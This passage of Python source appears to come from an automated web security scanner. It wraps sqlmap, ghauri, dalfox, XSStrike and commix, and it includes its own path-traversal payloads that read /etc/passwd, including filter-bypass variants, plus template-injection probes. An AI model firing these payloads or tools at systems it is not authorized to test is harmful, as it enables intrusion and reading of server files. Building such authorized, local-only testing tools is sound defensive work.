        # suggested fixing with --ignore-code. Harmless on a non-auth endpoint.
        cmd.extend(["--ignore-code", "401,403"])
    headers = _combined_headers_arg()
    if headers:
        cmd.extend(["--headers", headers])
    proc = _run(cmd, timeout=TIMEOUT_SQLMAP)
    output = (proc.stdout or "") + ("\n" + proc.stderr if proc.stderr else "")
    # Verified against sqlmap 1.10.11's actual source (lib/controller/controller.py):
    # "is vulnerable" is the real per-technique confirmation, printed even in
    # --batch mode (lib/core/common.py readInput echoes it before auto-answering).
    # "identified the following injection point" is the authoritative run summary.
    # The marker this replaced, "parameter appears to be injectable", does NOT
    # exist as a positive message anywhere in sqlmap — it only appears inside
    # NEGATIVE sentences for exotic techniques we never enable (e.g. "no
    # parameter appears to be injectable via XPath injection"), so it was both
    # useless (never a real match) and a latent false-positive risk.
    # Only these two post-confirmation markers count: both are printed ONLY after
    # sqlmap has actually validated an injection by sending payloads and comparing
    # responses, so a True here means a genuinely exploitable vector, not a guess.
    # The looser "is injectable" was dropped: it never matches a confirmed line
    # ("is '<technique>' injectable" has text between the words) and risked
    # catching a stray heuristic line.
    detected = _positive_detection(output, ("is vulnerable", "identified the following injection point"))
    # A tool-confirmed SQL injection is inherently a High-severity class, so it
    # is labeled High (not "Unclassified") the moment the tool confirms it, which
    # is what lets it surface in the report's Critical/High view. verified stays
    # False and the confidence note still asks for human reproduction: the label
    # reflects the vulnerability class, the exact per-instance CVSS still comes
    # from the human/baseline scoring pipeline. A non-detection stays Unclassified.
    return [_record("sqlmap", kind="finding" if detected else "tool_output", name="SQL injection candidate" if detected else "SQLmap execution output", severity="High" if detected else "Unclassified", confidence="Tool-indicated; human reproduction required", url=safe_url, method="POST" if data else "GET", parameter=param, evidence=output[-4000:], root_cause="Input may influence a database query." if detected else None, remediation="Use parameterized queries and least-privilege database accounts." if detected else None, verified=False, raw_output=output)]


def run_ghauri(url: str, param: str | None = None, data: str | None = None) -> list[dict[str, Any]]:
    safe_url = ensure_local_url(url)
    # --level 3 is ghauri's maximum detection level: on top of GET/POST points it
    # also tests the Cookie and other HTTP headers, mirroring the sqlmap --level=5
    # hardening. Ghauri has no destructive "risk" dial (it does not run data-
    # altering payloads), so raising the level only widens WHERE it looks.
    cmd = ["ghauri", "-u", safe_url, "--batch", "--level", "3"]
    if param:
        cmd.extend(["-p", param])
    if data:
        cmd.extend(["--data", data])
        # Same rationale as sqlmap: a login/register endpoint legitimately
        # returns 401/403 for placeholder credentials; ghauri's own --help
        # names 401 as exactly the kind of code to ignore here.
        cmd.extend(["--ignore-code", "401,403"])
    headers = _combined_headers_arg()
    if headers:
        cmd.extend(["--headers", headers])
    proc = _run(cmd, timeout=TIMEOUT_GHAURI)
    output = (proc.stdout or "") + ("\n" + proc.stderr if proc.stderr else "")
    # Ghauri mirrors sqlmap's output: it prints "parameter '...' is vulnerable"
    # and the summary "identified the following injection point(s)" only after it
    # confirms an injection. The previous bare "vulnerable"/"injection point"
    # substrings could match a partial or in-progress line; requiring the
    # confirmation phrasing keeps a True meaning a genuinely exploitable vector.
    detected = _positive_detection(output, ("is vulnerable", "identified the following injection point"))
    # Tool-confirmed SQLi -> High the moment it is confirmed (see run_sqlmap for
    # the full rationale); verified stays False pending human reproduction.
    return [_record("ghauri", kind="finding" if detected else "tool_output", name="SQL injection candidate" if detected else "Ghauri execution output", severity="High" if detected else "Unclassified", confidence="Tool-indicated; human reproduction required", url=safe_url, method="POST" if data else "GET", parameter=param, evidence=output[-4000:], root_cause="Input may influence a database query." if detected else None, remediation="Use parameterized queries and least-privilege database accounts." if detected else None, verified=False, raw_output=output)]


def run_dalfox(url: str, data: str | None = None) -> list[dict[str, Any]]:
    safe_url = ensure_local_url(url)
    # No --silence: confirmed live against dalfox 3.2.4 that its real summary
    # line is "XSS found N XSS" (e.g. "XSS found 0 XSS" for no finding) and
    # --silence suppresses exactly that line, keeping only POC output (which
    # is absent on a clean result, giving nothing to detect at all). None of
    # the markers this replaced ("poc:", "vulnerable", "triggered") appeared
    # anywhere in dalfox's real output — detection was previously unreliable.
    cmd = ["dalfox", "url", safe_url]
    if data:
        # dalfox needs the method set explicitly; -d alone does not imply POST.
        cmd.extend(["-X", "POST", "-d", data])
    # dalfox's -H is "can be specified multiple times" (its own --help), unlike
    # the single newline-joined --headers string sqlmap/ghauri/commix/xsstrike
    # take — so each header gets its own -H flag here, not _combined_headers_arg.
    for header_line in filter(None, (CURRENT_AUTH_HEADER, "Content-Type: application/json" if data else None)):
        cmd.extend(["-H", header_line])
    proc = _run(cmd, timeout=TIMEOUT_DALFOX)
    output = (proc.stdout or "") + ("\n" + proc.stderr if proc.stderr else "")
    # Require an actual proof-of-concept line, not the "XSS found N XSS" summary
    # count. Observed live (dalfox 3.2.4) against a local reflective endpoint: a
    # genuinely injectable param prints a "[POC][V]...Payload: <svg onload=...>"
    # line (V = payload verified to execute), while an HTML-escaped (safe) param
    # prints "XSS found 0 XSS" and NO [POC] line at all. Keying on "[poc]" means
    # a True here is a real, executable attack vector — a payload that actually
    # landed unfiltered in an executable context — not merely a reflected string.
    detected = _positive_detection(
        output, ("[poc]",),
        negative_markers=("not vulnerable", "not injectable", "no injection point", "no vulnerabilities found",
                           "not susceptible", "does not seem to be injectable", "do not appear to be injectable"),
    )
    # Tool-confirmed XSS -> High on confirmation (see run_sqlmap for the full
    # rationale); verified stays False pending human reproduction.
    return [_record("dalfox", kind="finding" if detected else "tool_output", name="XSS candidate" if detected else "Dalfox execution output", severity="High" if detected else "Unclassified", confidence="Tool-indicated; human reproduction required", url=safe_url, method="POST" if data else "GET", evidence=output[-4000:], root_cause="Input may be reflected or interpreted as executable markup/script." if detected else None, remediation="Apply context-aware output encoding and a restrictive Content Security Policy." if detected else None, verified=False, raw_output=output)]


def run_xsstrike(url: str, data: str | None = None) -> list[dict[str, Any]]:
    safe_url = ensure_local_url(url)
    if not XSSTRIKE_SCRIPT.is_file():
        raise FileNotFoundError(f"XSStrike script not found: {XSSTRIKE_SCRIPT}")
    cmd = [sys.executable, str(XSSTRIKE_SCRIPT), "-u", safe_url, "--skip"]
    if data:
        # XSStrike's own --json flag (confirmed in its argparse setup) tells it
        # to treat --data as a JSON body rather than form-urlencoded.
        cmd.extend(["--data", data, "--json"])
    headers = _combined_headers_arg()
    if headers:
        cmd.extend(["--headers", headers])
    proc = subprocess.run(
        cmd, capture_output=True, text=True, timeout=TIMEOUT_XSSTRIKE, cwd=str(XSSTRIKE_SCRIPT.parent), check=False,
    )
    output = (proc.stdout or "") + ("\n" + proc.stderr if proc.stderr else "")
    # "Efficiency: 100" is XSStrike's own confirmation that a payload reflects
    # fully unfiltered in an executable context — i.e. a working, executable XSS.
    # The previous markers were BOTH wrong, confirmed live against a local
    # reflective endpoint: "payload:" is printed for every candidate it fuzzes,
    # so it fired 1520 times even against an HTML-escaped (safe) param (a
    # guaranteed false positive -> false High), and "vulnerable" never appears in
    # XSStrike's output at all (0 hits, so it never detected anything). Against
    # the escaped param, efficiency peaked at 94 and "Efficiency: 100" occurred 0
    # times; against the injectable param it occurred on every working payload.
    # Keying on "efficiency: 100" makes a True mean a real executable attack
    # vector, not a reflected-but-filtered string.
    detected = _positive_detection(output, ("efficiency: 100",))
    # Tool-confirmed XSS -> High on confirmation (see run_sqlmap for the full
    # rationale); verified stays False pending human reproduction.
    return [_record("xsstrike", kind="finding" if detected else "tool_output", name="XSS candidate" if detected else "XSStrike execution output", severity="High" if detected else "Unclassified", confidence="Tool-indicated; human reproduction required", url=safe_url, method="POST" if data else "GET", evidence=output[-4000:], root_cause="Input may be reflected or interpreted as executable markup/script." if detected else None, remediation="Apply context-aware output encoding and a restrictive Content Security Policy." if detected else None, verified=False, raw_output=output)]


def run_commix(url: str, param: str | None = None, data: str | None = None) -> list[dict[str, Any]]:
    safe_url = ensure_local_url(url)
    if not COMMIX_SCRIPT.is_file():
        raise FileNotFoundError(f"Commix script not found: {COMMIX_SCRIPT}")
    # --level=3 (not the default 1): verified in commix's own source
    # (utils/settings.py COOKIE_INJECTION_LEVEL=2, HTTP_HEADER_INJECTION_LEVEL=3)
    # that this widens WHICH inputs get tested (+ cookies, + other HTTP
    # headers), not how aggressive/destructive the techniques are — the
    # default technique set already covers all 4 of commix's methods (rbtf).
    cmd = [sys.executable, str(COMMIX_SCRIPT), "--url", safe_url, "--batch", "--level=3"]
    if param:
        cmd.extend(["-p", param])
    if data:
        # commix auto-detects JSON from --data's content too (confirmed in its
        # source: JSON_RECOGNITION_REGEX applied to the raw --data string).
        cmd.extend(["--data", data])
        # Same rationale as sqlmap/ghauri: a login/register endpoint
        # legitimately returns 401/403 for placeholder credentials; commix's
        # own extended help (-hh) documents --ignore-code=401 for exactly this.
        cmd.extend(["--ignore-code", "401,403"])
    headers = _combined_headers_arg()
    if headers:
        cmd.extend(["--headers", headers])
    proc = subprocess.run(
        cmd, capture_output=True, text=True, timeout=TIMEOUT_COMMIX, cwd=str(COMMIX_SCRIPT.parent), check=False,
    )
    output = (proc.stdout or "") + ("\n" + proc.stderr if proc.stderr else "")
    # Tightened to match the other exploit tools (sqlmap/ghauri/dalfox/xsstrike):
    # a bare "vulnerable" substring also matches commix's own in-progress/heuristic
    # phrasing ("might be vulnerable", "appears to be vulnerable") and banner text,
    # which are NOT confirmations and would mislabel a non-finding as Critical —
    # the single highest-impact severity here. Commix prints the exact phrase
    # "is vulnerable to" (e.g. "The (GET) parameter 'x' is vulnerable to ...
    # Command Injection technique") ONLY after it validates an injection by
    # sending payloads and comparing responses, and "os-shell"/"pseudo-terminal
    # shell" appear only once an interactive shell is actually obtained. Keying
    # on these makes a True a genuinely exploitable command-injection vector.
    detected = _positive_detection(output, ("is vulnerable to", "os-shell", "pseudo-terminal shell"))
    # Tool-confirmed OS command injection is effectively remote code execution,
    # the highest-impact class here -> Critical on confirmation (see run_sqlmap
    # for the full rationale); verified stays False pending human reproduction.
    return [_record("commix", kind="finding" if detected else "tool_output", name="Command injection candidate" if detected else "Commix execution output", severity="Critical" if detected else "Unclassified", confidence="Tool-indicated; human reproduction required", url=safe_url, method="POST" if data else "GET", parameter=param, evidence=output[-4000:], root_cause="Input may influence an operating-system command." if detected else None, remediation="Avoid shell invocation with user input; use fixed executable/argument arrays and strict allow-lists." if detected else None, verified=False, raw_output=output)]


def _with_param_value(url: str, param: str, value: str) -> str:
    """Return `url` with query parameter `param` set to `value`, preserving the
    other parameters. Used by the built-in LFI/SSTI probes to inject a single
    payload into one observed parameter without disturbing the rest of the query.
    """
    parts = urlsplit(url)
    pairs = parse_qsl(parts.query, keep_blank_values=True)
    new_pairs = [(k, value if k == param else v) for k, v in pairs]
    if param not in [k for k, _ in pairs]:
        new_pairs.append((param, value))
    return urlunsplit(parts._replace(query=urlencode(new_pairs)))


# Built-in path-traversal payloads: climb enough levels to reach the filesystem
# root from any plausible app directory, then read /etc/passwd. Plain, encoded,
# and a dot/slash-filter bypass variant are all tried; confirmation keys ONLY on
# the literal first-line content of /etc/passwd, which no benign response emits.
_LFI_PAYLOADS = (
    "../../../../../../../../etc/passwd",
    "../../../../../../../../etc/passwd%00",
    "....//....//....//....//....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "/etc/passwd",
)
_LFI_MARKER = "root:x:0:0:"


def run_lfi(url: str, param: str) -> list[dict[str, Any]]:
    """Confirm local file inclusion / path traversal on one observed parameter.

    Injects traversal payloads targeting /etc/passwd into `param` and confirms
    ONLY on the unambiguous marker ``root:x:0:0:`` (the literal first line of
    /etc/passwd). No external binary: a small requests-based probe. Reading an
    arbitrary server file is High severity (information disclosure that commonly
    leads to credential/source exposure); verified stays False pending human
    reproduction.
    """
    safe_url = ensure_local_url(url)
    attempts: list[str] = []
    detected = False
    hit_payload = None
    snippet = ""
    for payload in _LFI_PAYLOADS:
        probe = _with_param_value(safe_url, param, payload)
        attempts.append(probe)
        try:
            resp = requests.get(probe, timeout=REQUEST_TIMEOUT, headers=_auth_header_dict(), allow_redirects=True)
        except requests.RequestException as exc:
            attempts.append(f"  -> request error: {type(exc).__name__}: {exc}")
            continue
        body = resp.text or ""
        if _LFI_MARKER in body:
            detected = True
            hit_payload = payload
            idx = body.find(_LFI_MARKER)
            snippet = body[max(0, idx - 40): idx + 400]
            break
    output = "Tested payloads:\n" + "\n".join(attempts)
    if detected:
        output += f"\n\nCONFIRMED: '{_LFI_MARKER}' returned for payload {hit_payload!r}\n--- leaked content ---\n{snippet}"
    return [_record(
        "lfi",
        kind="finding" if detected else "tool_output",
        name="Local file inclusion candidate" if detected else "LFI probe output",
        severity="High" if detected else "Unclassified",
        confidence="Tool-confirmed (/etc/passwd content returned); human reproduction required" if detected else "No traversal marker returned",
        url=safe_url, method="GET", parameter=param,
        evidence=(snippet or output)[:4000],
        root_cause="A request parameter is used to build a filesystem path without containment, allowing path traversal." if detected else None,
        remediation="Resolve the requested path and reject anything outside an allow-listed base directory; never pass user input to file APIs directly." if detected else None,
        verified=False, raw_output=output[-6000:],
    )]


# SSTI probes: each payload evaluates to a value that (a) cannot plausibly occur
# by chance and (b) is NOT the literal payload text, so a match proves the engine
# EVALUATED the expression rather than merely reflecting it. 1234*5678=7006652
# covers Jinja2/Twig ({{...}}) and Freemarker/Velocity/Spring-EL (${...}); the
# string-repetition {{7*'7'}}=7777777 is a Jinja/Twig-specific confirmation.
_SSTI_PROBES = (
    ("{{1234*5678}}", "7006652"),
    ("${1234*5678}", "7006652"),
    ("#{1234*5678}", "7006652"),
    ("{{7*'7'}}", "7777777"),
    ("<%= 1234*5678 %>", "7006652"),
)


def run_ssti(url: str, param: str) -> list[dict[str, Any]]:
    """Confirm server-side template injection on one observed parameter.

    Injects an arithmetic marker into `param` and confirms ONLY when the computed
    result appears in the response AND the literal payload does NOT — that pair
    proves server-side evaluation, not harmless reflection. No external binary.
    Template injection is an RCE-class issue -> Critical on confirmation; verified
    stays False pending human reproduction.
    """
    safe_url = ensure_local_url(url)
    attempts: list[str] = []
    detected = False
    hit = None
    snippet = ""
    for payload, expected in _SSTI_PROBES:
        probe = _with_param_value(safe_url, param, payload)
        attempts.append(f"{payload} -> expect {expected}")
        try:
            resp = requests.get(probe, timeout=REQUEST_TIMEOUT, headers=_auth_header_dict(), allow_redirects=True)
        except requests.RequestException as exc:
            attempts.append(f"  -> request error: {type(exc).__name__}: {exc}")
            continue
        body = resp.text or ""
        # Evaluated (expected present) AND not merely reflected (literal absent).
        if expected in body and payload not in body:
            detected = True
            hit = (payload, expected)
            idx = body.find(expected)
            snippet = body[max(0, idx - 60): idx + 200]
            break
    output = "Tested probes:\n" + "\n".join(attempts)
    if detected:
        output += f"\n\nCONFIRMED: payload {hit[0]!r} evaluated to {hit[1]!r} (not reflected literally)\n--- context ---\n{snippet}"
    return [_record(
        "ssti",
        kind="finding" if detected else "tool_output",
        name="Server-side template injection candidate" if detected else "SSTI probe output",
        severity="Critical" if detected else "Unclassified",
        confidence="Tool-confirmed (expression evaluated server-side); human reproduction required" if detected else "No payload evaluated",
        url=safe_url, method="GET", parameter=param,
        evidence=(snippet or output)[:4000],
        root_cause="User input is rendered inside a server-side template and evaluated as code." if detected else None,
        remediation="Never build templates from user input; pass user data only as sandboxed template variables, and use a logic-less/sandboxed engine." if detected else None,
        verified=False, raw_output=output[-6000:],
    )]


TOOL_FUNCTIONS = {
    "subfinder": run_subfinder,
    "amass": run_amass,
    "assetfinder": run_assetfinder,
    "naabu": run_naabu,
    "nmap": run_nmap,
    "katana": run_katana,
    "hakrawler": run_hakrawler,
    "arjun": run_arjun,
    "ffuf": run_ffuf,
    "gobuster": run_gobuster,
    "nuclei": run_nuclei,
    "nikto": run_nikto,
    "zap": run_zap,
    "sqlmap": run_sqlmap,
    "ghauri": run_ghauri,
    "dalfox": run_dalfox,
    "xsstrike": run_xsstrike,
    "commix": run_commix,
    "lfi": run_lfi,
    "ssti": run_ssti,
}


def validate_registry() -> list[str]:
    """Return registry inconsistencies, if any."""
    issues: list[str] = []
    listed = [tool for category in TOOL_CATEGORIES.values() for tool in category.get("tools", [])]
    for tool in listed:
        if tool not in TOOL_FUNCTIONS:
            issues.append(f"{tool} is listed in TOOL_CATEGORIES but missing from TOOL_FUNCTIONS")
        if tool not in TOOL_ARGUMENT_SCHEMAS:
            issues.append(f"{tool} is listed in TOOL_CATEGORIES but missing an argument schema")
    for tool in TOOL_FUNCTIONS:
        if tool not in listed:
            issues.append(f"{tool} exists in TOOL_FUNCTIONS but is not listed in TOOL_CATEGORIES")
    duplicates = sorted({tool for tool in listed if listed.count(tool) > 1})
    issues.extend(f"{tool} is listed more than once" for tool in duplicates)
    return issues
